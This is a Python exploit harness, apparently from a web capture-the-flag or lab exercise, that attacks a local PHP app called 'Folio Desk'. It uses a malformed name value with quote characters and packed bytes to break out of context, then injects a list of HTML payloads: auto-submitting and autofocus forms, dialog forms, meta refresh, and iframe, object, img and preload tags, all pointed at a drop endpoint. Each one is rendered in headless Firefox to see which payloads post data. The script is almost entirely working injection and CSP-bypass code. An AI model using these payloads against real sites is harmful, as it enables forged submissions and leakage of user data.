#!/usr/bin/env python3
from __future__ import annotations

import json
import os
import re
import shlex
import struct
import subprocess
import urllib.error
import urllib.parse
import urllib.request
from pathlib import Path


ROOT = Path(__file__).resolve().parent
BASE = f"http://127.0.0.1:{os.environ.get('APP_PORT', '28080')}"
CONTAINER = "xdd-codex08-local"


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


OPENER = urllib.request.build_opener(NoRedirect)


def req(path_or_url: str, data: bytes | None = None, headers: dict[str, str] | None = None):
    url = path_or_url if path_or_url.startswith("http") else BASE + path_or_url
    request = urllib.request.Request(url, data=data, headers=headers or {})
    try:
        with OPENER.open(request, timeout=10) as res:
            return res.status, dict(res.headers), res.read(1_000_000)
    except urllib.error.HTTPError as exc:
        return exc.code, dict(exc.headers), exc.read(1_000_000)


def docker_exec(script: str, timeout: int = 30) -> subprocess.CompletedProcess[str]:
    return subprocess.run(
        ["docker", "exec", CONTAINER, "bash", "-lc", script],
        text=True,
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
        timeout=timeout,
    )


def ensure_container() -> None:
    status = subprocess.run(
        ["docker", "inspect", "-f", "{{.State.Running}}", CONTAINER],
        text=True,
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
    )
    if status.returncode != 0 or status.stdout.strip() != "true":
        raise RuntimeError(f"{CONTAINER} is not running; start it with 02_build_run_local_stack.sh")
    root_status, _headers, body = req("/")
    if root_status != 200 or b"Folio Desk" not in body:
        raise RuntimeError(f"local app not reachable at {BASE}, status={root_status}")


def clear_drop(slot: str) -> None:
    php = f"""
php -r 'require "/var/www/html/src/common.php"; @unlink(drop_path({json.dumps(slot)}));'
"""
    p = docker_exec(php)
    if p.returncode != 0:
        raise RuntimeError(f"clear_drop failed slot={slot} stdout={p.stdout!r} stderr={p.stderr!r}")


def read_drop(slot: str) -> str:
    status, headers, body = req("/drop.php?" + urllib.parse.urlencode({"slot": slot}))
    text = body.decode("utf-8", "replace")
    value = ""
    m = re.search(r"<pre>(.*?)</pre>", text, re.S | re.I)
    if m:
        value = (
            m.group(1)
            .replace("&lt;", "<")
            .replace("&gt;", ">")
            .replace("&amp;", "&")
            .replace("&quot;", '"')
            .replace("&#039;", "'")
        )
    return json.dumps({"status": status, "csp": headers.get("Content-Security-Policy", ""), "value": value})


def create_raw_carry_view(markup: str, label: str) -> str:
    name = b"''''" + struct.pack("<H", 0x1800)
    body = b"&".join(
        [
            b"name=" + urllib.parse.quote_from_bytes(name).encode(),
            b"memo=",
            b"slot=codex08-auto-post-" + urllib.parse.quote(label).encode(),
        ]
    )
    status, headers, _body = req("/draft.php", body, {"Content-Type": "application/x-www-form-urlencoded"})
    loc = headers.get("Location", "")
    if status != 303 or "id=" not in loc:
        raise RuntimeError(f"draft failed label={label} status={status} loc={loc!r}")
    return loc + "&" + urllib.parse.urlencode({"carry": markup})


def run_firefox_internal(internal_path: str, timeout: int = 9) -> dict:
    url = "http://127.0.0.1:8080" + internal_path
    cmd = f"""
set -euo pipefail
profile="$(mktemp -d /tmp/codex08-autopost.XXXXXX)"
timeout {timeout}s firefox-esr --headless --new-instance --no-remote --profile "$profile" \
  --screenshot /tmp/codex08_autopost.png {shlex.quote(url)} \
  >/tmp/codex08_autopost.out 2>/tmp/codex08_autopost.err || true
sleep 0.5
cat /tmp/codex08_autopost.out /tmp/codex08_autopost.err || true
rm -rf "$profile"
"""
    p = docker_exec(cmd, timeout=timeout + 5)
    return {"returncode": p.returncode, "stdout_tail": p.stdout[-1000:], "stderr_tail": p.stderr[-1000:]}


def tag_cases() -> list[tuple[str, str, str]]:
    cases = []
    payload = "codex08_autopost_body"
    def add(label: str, markup: str) -> None:
        cases.append((label, "codex08_autopost_" + label.replace("-", "_"), markup))

    add("plain-form", '<form method="post" action="/drop.php?slot={slot}"><input name="x" value="' + payload + '"></form>')
    add("autofocus-submit", '<form method="post" action="/drop.php?slot={slot}"><input name="x" value="' + payload + '"><input type="submit" autofocus value="go"></form>')
    add("input-image", '<form method="post" action="/drop.php?slot={slot}"><input name="x" value="' + payload + '"><input type="image" src="/assets/app.css" autofocus></form>')
    add("button-autofocus", '<form id="f" method="post" action="/drop.php?slot={slot}"><input name="x" value="' + payload + '"></form><button form="f" autofocus>go</button>')
    add("dialog-form", '<dialog open><form method="dialog" action="/drop.php?slot={slot}"><input name="x" value="' + payload + '"><button autofocus>go</button></form></dialog>')
    add("meta-get-control", '<meta http-equiv="refresh" content="0;url=/drop.php?slot={slot}">')
    add("iframe-drop-get", '<iframe src="/drop.php?slot={slot}"></iframe>')
    add("object-drop-get", '<object data="/drop.php?slot={slot}"></object>')
    add("img-drop-get", '<img src="/drop.php?slot={slot}">')
    add("preload-drop-get", '<link rel="preload" as="fetch" href="/drop.php?slot={slot}" crossorigin>')
    add("srcdoc-form", '<iframe srcdoc=\'<form method="post" action="/drop.php?slot={slot}"><input name="x" value="' + payload + '"><input type="submit" autofocus></form>\'></iframe>')
    return cases


def main() -> int:
    ensure_container()
    results = []
    for label, slot, tmpl in tag_cases():
        clear_drop(slot)
        markup = tmpl.format(slot=urllib.parse.quote(slot))
        loc = create_raw_carry_view(markup, label)
        ff = run_firefox_internal(loc)
        drop_state = json.loads(read_drop(slot))
        results.append(
            {
                "label": label,
                "slot": slot,
                "markup": markup,
                "location": loc,
                "drop": drop_state,
                "stored": drop_state.get("value", ""),
                "firefox": ff,
            }
        )
    report = {
        "base": BASE,
        "results": results,
        "stored_labels": [r["label"] for r in results if r["stored"]],
        "nonempty_values": {r["label"]: r["stored"] for r in results if r["stored"]},
    }
    (ROOT / "18_auto_post_drop_census.json").write_text(json.dumps(report, indent=2, sort_keys=True))
    lines = ["# auto post/drop census", f"base={BASE}"]
    for r in results:
        lines.append(f"{r['label']}: stored={r['stored']!r}")
    lines.append("stored_labels=" + json.dumps(report["stored_labels"]))
    (ROOT / "18_auto_post_drop_census.out").write_text("\n".join(lines) + "\n")
    print("\n".join(lines))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
